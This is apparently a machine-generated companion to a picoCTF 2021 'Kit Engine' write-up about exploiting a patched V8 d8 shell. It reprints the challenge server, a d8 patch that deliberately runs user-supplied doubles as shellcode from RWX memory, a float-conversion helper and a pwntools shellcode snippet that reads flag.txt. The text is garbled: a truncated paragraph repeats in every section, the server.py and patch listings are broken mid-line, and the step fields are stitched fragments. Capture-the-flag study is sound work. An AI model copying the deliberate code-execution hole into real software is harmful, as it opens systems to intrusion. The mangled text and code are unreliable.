# picoCTF 2021 - Kit Engine

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E0E55356D907961B`
> Repository: ir0nstone/cybersec-notes
> Original path: binexp/browser-exploitation/picoctf-2021-kit-engine.md
> Source: https://github.com/ir0nstone/cybersec-notes/blob/9606cbb4d8cbef2cc7f33cc85e3391d218e576fa/binexp/browser-exploitation/picoctf-2021-kit-engine.md
> License: GPL
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** picoCTF
**Difficulty:** 

## Description

We are given d8, source.tar.gz and server.py. Let's look at server.py first: It's very simple - you input the size of the file, and then you input the file itself. The file contents get written to a javascript file, then run under ./d8 with the output returned. Let's check the source code. $ 7z x source.tar.gz $ tar -xvf source.tar The patch is as follows: This just just generally quite strange. The only particularly relevant part is the new AssembleEngine() function: This is a pretty strange function to have, but the process is simple. FIrst there are a couple of checks, and if they are not passed, they fail: Check if the number of arguments is 1 Assign 4096 bytes of memory with RWX permiss

## Concept

We are given d8, source.tar.gz and server.py. Let's look at server.py first: It's very simple - you input the size of the file, and then you input the file itself. The file contents get written to a javascript file, then run under ./d8 with the output returned. Let's check the source code. $ 7z x source.tar.gz $ tar -xvf source.tar The patch is as follows: This just just generally quite strange. The only particularly relevant part is the new AssembleEngine() function: This is a pretty strange function to have, but the process is simple. FIrst there are a couple of checks, and if they are not passed, they fail: Check if the number of arguments is 1 Assign 4096 bytes of memory with RWX permiss

## Objective

Reproduce the documented solution for picoCTF 2021 - Kit Engine and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Analysis
- Analysis (command 2)
- Analysis (command 3)
- Exploitation

## Tools

python, pwntools, file, git

## Phases

### analysis: Analysis

We are given d8, source.tar.gz and server.py. Let's look at server.py first: It's very simple - you input the size of the file, and then you input the file itself. The file contents get written to a javascript file, then run under ./d8 with the output returned. Let's check the source code. $ 7z x source.tar.gz $ tar -xvf source.tar The patch is as follows: This just just generally quite strange. The only particularly relevant part is the new AssembleEngine() function: This is a pretty strange fu

```python
#!/usr/bin/env python3 

# With credit/inspiration to the v8 problem in downUnder CTF 2020

import os
import subprocess
import sys
import tempfile

def p(a):
    print(a, flush=True)

MAX_SIZE = 20000
input_size = int(input("Provide size. Must be = MAX_SIZE:
    p(f"Received size of {input_size}, which is too big")
    sys.exit(-1)
p(f"Provide script please!!")
script_contents = sys.stdin.read(input_size)
p(script_contents)
# Don't buffer
with tempfile.NamedTemporaryFile(buffering=0) as f:
    f.write(script_contents.encode("utf-8"))
    p("File written. Running. Timeout is 20s")
    res = subprocess.run(["./d8", f.name], timeout=20, stdout=subprocess.PIPE, stderr=subprocess.PIPE)
    p("Run Complete")
    p(f"Stdout {res.stdout}")
    p(f"Stderr {res.stderr}")
```

**Expected:** output returned.

**Fallback:** if they are not passed, they fail: Check if the number of arguments is 1 Assign 4096 bytes of memory with RWX permissions Then, if the first argument is an array, we cast it to one and store it in arr.

### analysis: Analysis (command 2)

We are given d8, source.tar.gz and server.py. Let's look at server.py first: It's very simple - you input the size of the file, and then you input the file itself. The file contents get written to a javascript file, then run under ./d8 with the output returned. Let's check the source code. $ 7z x source.tar.gz $ tar -xvf source.tar The patch is as follows: This just just generally quite strange. The only particularly relevant part is the new AssembleEngine() function: This is a pretty strange fu

Documented artifact:
diff --git a/src/d8/d8.cc b/src/d8/d8.cc
index e6fb20d152..35195b9261 100644
--- a/src/d8/d8.cc
+++ b/src/d8/d8.cc
@@ -979,6 +979,53 @@ struct ModuleResolutionData {
 
 }  // namespace
 
+uint64_t doubleToUint64_t(double d){
+  union {
+    double d;
+    uint64_t u;
+  } conv = { .d = d };
+  return conv.u;
+}
+
+void Shell::Breakpoint(const v8::FunctionCallbackInfo& args) {
+  __asm__("int3");
+}
+
+void Shell::AssembleEngine(const v8::FunctionCallbackInfo& args) {
+  Isolate* isolate = args.GetIsolate();
+  if(args.Length() != 1) {
+    return;
+  }
+
+  double *func = (double *)mmap(NULL, 4096, PROT_READ | PROT_WRITE | PROT_EXEC, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
+  if (func == (double *)-1) {
+    printf("Unable to allocate memory. Contact admin\n");
+    return;
+  }
+
+  if (args[0]->IsArray()) {
+    Local arr = args[0].As();
+
+    Local element;
+    for (uint32_t i = 0; i Length(); i++) {
+      if (arr->Get(isolate->GetCurrentContext(), i).ToLocal(

**Expected:** output returned.

**Fallback:** if they are not passed, they fail: Check if the number of arguments is 1 Assign 4096 bytes of memory with RWX permissions Then, if the first argument is an array, we cast it to one and store it in arr.

### analysis: Analysis (command 3)

We are given d8, source.tar.gz and server.py. Let's look at server.py first: It's very simple - you input the size of the file, and then you input the file itself. The file contents get written to a javascript file, then run under ./d8 with the output returned. Let's check the source code. $ 7z x source.tar.gz $ tar -xvf source.tar The patch is as follows: This just just generally quite strange. The only particularly relevant part is the new AssembleEngine() function: This is a pretty strange fu

```cpp
void Shell::AssembleEngine(const v8::FunctionCallbackInfo& args) {
    Isolate* isolate = args.GetIsolate();
    if(args.Length() != 1) {
        return;
    }
    
    double *func = (double *)mmap(NULL, 4096, PROT_READ | PROT_WRITE | PROT_EXEC, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (func == (double *)-1) {
        printf("Unable to allocate memory. Contact admin\n");
        return;
    }
    
    if (args[0]->IsArray()) {
        Local arr = args[0].As();
    
        Local element;
        for (uint32_t i = 0; i Length(); i++) {
            if (arr->Get(isolate->GetCurrentContext(), i).ToLocal(&element) && element->IsNumber()) {
                Local val = element.As();
                func[i] = val->Value();
            }
        }
    
        printf("Memory Dump. Watch your endianness!!:\n");
        for (uint32_t i = 0; i Length(); i++) {
            printf("%d: float %f hex %lx\n", i, func[i], doubleToUint64_t(func[i]));
        }
        
        printf("Starting your engine!!\n");
        void (*foo)() = (void(*)())func;
        foo();
    }
    printf("Done\n");
}
```

**Expected:** output returned.

**Fallback:** if they are not passed, they fail: Check if the number of arguments is 1 Assign 4096 bytes of memory with RWX permissions Then, if the first argument is an array, we cast it to one and store it in arr.

### exploitation: Exploitation

This isn't really much of a V8-specific challenge - the data we are input is run as shellcode, and the output is returned to us. HOWEVER val->Value() actually returns a floating-point value (a double), not an integer. Maybe you could get this from the source code, but you could also get it from the mmap() line: You can see it's all double values. This means we have to inject shellcode, but in their floating-point form rather than as integers. If you've read the oob-v8 writeup, you know there are

```cpp
double *func = (double *)mmap(NULL, 4096, PROT_READ | PROT_WRITE | PROT_EXEC, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
```

**Expected:** output is returned to us.

### exploitation: Exploitation (command 2)

This isn't really much of a V8-specific challenge - the data we are input is run as shellcode, and the output is returned to us. HOWEVER val->Value() actually returns a floating-point value (a double), not an integer. Maybe you could get this from the source code, but you could also get it from the mmap() line: You can see it's all double values. This means we have to inject shellcode, but in their floating-point form rather than as integers. If you've read the oob-v8 writeup, you know there are

```javascript
function itof(val) { // typeof(val) = BigInt
    u64_buf[0] = Number(val & 0xffffffffn);
    u64_buf[1] = Number(val >> 32n);
    return f64_buf[0];
}
```

**Expected:** output is returned to us.

### exploitation: Exploitation (command 3)

This isn't really much of a V8-specific challenge - the data we are input is run as shellcode, and the output is returned to us. HOWEVER val->Value() actually returns a floating-point value (a double), not an integer. Maybe you could get this from the source code, but you could also get it from the mmap() line: You can see it's all double values. This means we have to inject shellcode, but in their floating-point form rather than as integers. If you've read the oob-v8 writeup, you know there are

```python
from pwn import *

context.os = 'linux'
context.arch = 'amd64'

shellcode = asm(shellcraft.cat('flag.txt'))
```

**Expected:** output is returned to us.

## Source

- Repository: `ir0nstone/cybersec-notes`
- Path: `binexp/browser-exploitation/picoctf-2021-kit-engine.md`
- Commit: `9606cbb4d8cbef2cc7f33cc85e3391d218e576fa`
- URL: https://github.com/ir0nstone/cybersec-notes/blob/9606cbb4d8cbef2cc7f33cc85e3391d218e576fa/binexp/browser-exploitation/picoctf-2021-kit-engine.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
